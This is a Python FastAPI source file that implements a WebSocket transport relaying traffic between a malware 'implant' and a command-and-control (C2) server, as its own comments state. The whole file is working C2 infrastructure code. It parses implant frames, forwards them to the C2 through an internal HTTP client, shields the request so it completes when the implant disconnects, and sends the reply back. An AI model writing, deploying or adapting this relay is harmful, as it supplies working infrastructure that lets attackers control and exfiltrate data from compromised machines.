import asyncio

from fastapi import APIRouter, WebSocket, WebSocketDisconnect

from .http_utils import internal_client

router = APIRouter()

_http = None


@router.websocket("/ws")
async def ws_transport(ws: WebSocket):
    global _http
    await ws.accept()

    if _http is None:
        _http = internal_client()

    try:
        while True:
            data = await ws.receive_bytes()
            # Split on bytes: the body is a binary frame and must not be decoded.
            parts = data.split(b"\n", 2)
            path = parts[0].decode("utf-8", errors="replace") if parts else "/"
            hdrs_str = parts[1].decode("utf-8", errors="replace") if len(parts) > 1 else ""
            body = parts[2] if len(parts) > 2 else b""

            headers = {}

            headers.setdefault("X-Via", "ws")
            if hdrs_str:
                for line in hdrs_str.split("\r\n"):
                    if ":" in line:
                        k, v = line.split(":", 1)
                        headers[k.strip()] = v.strip()

            async def _forward():
                if body:
                    r = await _http.post(path, content=body, headers=headers)
                else:
                    r = await _http.get(path, headers=headers)
                return r.content

            # The implant closes the WebSocket right after it sends. When that
            # happens the handler is cancelled, and a plain await would abort the
            # request to the C2 half-way through the body. Shield the forward so
            # it always reaches the C2, then try to send the answer back.
            task = asyncio.create_task(_forward())
            try:
                resp = await asyncio.shield(task)
                await ws.send_bytes(resp)
            except asyncio.CancelledError:
                raise
            except Exception:
                try:
                    await ws.send_bytes(b"")
                except Exception:
                    pass

    except WebSocketDisconnect:
        pass
    except Exception:
        pass
